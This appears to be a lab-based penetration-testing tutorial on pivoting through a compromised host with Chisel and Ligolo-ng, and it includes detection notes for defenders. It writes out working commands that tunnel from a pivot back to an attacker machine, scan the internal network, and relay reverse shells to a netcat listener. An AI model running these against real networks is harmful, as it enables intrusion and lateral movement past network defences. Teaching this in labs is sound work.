---
layout: post
title:  "Pivoting without SSH: Chisel and Ligolo-ng"
description: "Reverse SOCKS with Chisel versus a real tunnel interface with Ligolo-ng, and why SYN scans fail through proxychains but not through Ligolo."
date:   2025-03-18 09:00:00 +0000
categories: tutorials
tags: [pivoting, chisel, ligolo, oscp]
---

SSH forwarding is lovely when there is an SSH server to forward through. Often there is not: you have a reverse shell on a Windows IIS box, or a web shell on an appliance with no `sshd`, and you still need to reach the network behind it. Two tools cover almost every case — **Chisel**, which builds a SOCKS proxy over HTTP, and **Ligolo-ng**, which gives you a real network interface. They solve the same problem in very different ways, and the difference decides whether `nmap -sS` works.

This uses the same lab as the [SSH forwarding post](/posts/ssh-port-forwarding/): `kali` (10.10.14.5) can reach the pivot `web01` (10.10.14.20 / 172.16.5.20), and `db01` (172.16.5.30) sits on the internal network, reachable only through the pivot.

## Chisel: a SOCKS proxy over HTTP

Chisel is a single Go binary that tunnels TCP over an HTTP/WebSocket connection — useful because HTTP egress is often the one thing a locked-down host *can* do. You run a **server** on your box and a **client** on the pivot. "Reverse" mode means the client dials out to you and you get the proxy, which is what you want when the pivot can only make outbound connections.

On your box:

```
kali$ ./chisel server -p 8443 --reverse
server: Reverse tunnelling enabled
server: Listening on http://0.0.0.0:8443
```

On the pivot, connect back and ask for a reverse SOCKS proxy (`R:` = remote, `socks` = dynamic):

```
dev@web01$ ./chisel client 10.10.14.5:8443 R:1090:socks
client: Connected (Latency 810µs)
```

A SOCKS5 proxy is now live on `kali:1090`, fed from `web01`:

```
kali$ curl --socks5-hostname 127.0.0.1:1090 http://172.16.5.30/
DB01 here. You are 172.16.5.20
```

You can also forward a single port instead of a whole proxy — the same `remote:local` grammar as SSH `-R`:

```
dev@web01$ ./chisel client 10.10.14.5:8443 R:8005:172.16.5.30:80
kali$ curl http://127.0.0.1:8005/
DB01 here. You are 172.16.5.20
```

Because Chisel hands you a **SOCKS proxy**, it inherits the proxy's one limitation: raw SYN scans cannot travel through it. You drive everything with proxychains and `nmap -sT`, exactly as covered in the SSH post. That is fine, but connect scans through a proxy are slow and noisy, which is where the other tool earns its keep.

## Ligolo-ng: a real interface, no proxychains

Ligolo-ng takes a different route. Instead of a proxy, it creates a **TUN interface** on your attacker box and routes a chosen subnet through the agent on the pivot. Your tools then speak to `172.16.5.0/24` as if it were just another route in your kernel's table — no `proxychains`, no `--socks5-hostname`, and **SYN scans work natively**.

It has two pieces, confusingly named from the attacker's point of view: the **proxy** runs on your box, the **agent** runs on the pivot.

On your box, start the proxy (a `-selfcert` test certificate saves setting up TLS):

```
kali$ ./proxy -selfcert -laddr 0.0.0.0:11601
```

On the pivot, start the agent pointing back at you:

```
dev@web01$ ./agent -connect 10.10.14.5:11601 -ignore-cert
```

In the proxy console, select the session and stand up the interface and route:

```
ligolo-ng » session
ligolo-ng » interface_create --name ligolo
ligolo-ng » route_add --name ligolo --route 172.16.5.0/24
ligolo-ng » tunnel_start --tun ligolo
```

Now look at your own routing table — the internal network points at the `ligolo` interface:

```
kali$ ip route
172.16.5.0/24 dev ligolo
```

And a **real SYN scan** reaches straight through it, fast and accurate:

```
kali$ nmap -Pn -n -sS -p 80,81 172.16.5.30
PORT   STATE  SERVICE
80/tcp open   http
81/tcp closed hosts2-ns
```

That `81/tcp closed` is the tell. A SYN scan can only distinguish *open* from *closed* from *filtered* when it sees the real RST, which a SOCKS proxy would have swallowed. Through Ligolo you get the truth. Curl, Metasploit, `smbclient`, anything at all — they all just work against `172.16.5.30` with no proxy wrapper.

## Reaching the pivot's own services, and connecting back

Two more things you will want.

To hit a service bound to the pivot's **own loopback**, Ligolo reserves the address `240.0.0.1`: traffic you send there comes out on the agent's `127.0.0.1`. So `web01`'s admin panel on `127.0.0.1:8080` becomes:

```
kali$ curl http://240.0.0.1:8080/
WEB01 admin panel here. You are 127.0.0.1
```

To catch a **reverse shell** from a deep internal host that cannot route back to you, add a listener on the agent that forwards to your box:

```
ligolo-ng » listener_add --addr 0.0.0.0:4446 --to 127.0.0.1:4446 --tcp
```

Now anything on the internal network that connects to `web01:4446` is delivered to `kali:4446`, where your `nc -lvnp 4446` is waiting.

## Which one, and when

- **Chisel** when all you have is outbound HTTP, when you need something tiny and static, or when the target is awkward about TUN devices. Accept that you live in proxychains + connect-scan land.
- **Ligolo-ng** when you can run its agent and want a real interface — faster, cleaner scans, no proxychains gymnastics, and the natural choice once you are doing serious internal work. It needs `/dev/net/tun` on your attacker box (it is almost always there on Kali).

Both are single Go binaries you cross-compile for the target's OS and drop in place, which is their real advantage over SSH: nothing needs to be installed on the victim.

## What defenders see

A persistent outbound WebSocket to an odd port, or an agent beaconing to an external host, is the signal for Chisel; the binary's name and its `R:...:socks` arguments give it away on the host. Ligolo is quieter on the host but creates a new TUN interface on *your* machine and a steady encrypted session from the pivot. On the network, both look like one long-lived outbound TLS/HTTP connection from a server that should not be making one — which, as with SSH forwarding, is the thing worth alerting on. Egress filtering that only permits known destinations breaks all of it, and is covered in [why your reverse shell dies](/posts/why-your-reverse-shell-dies/).
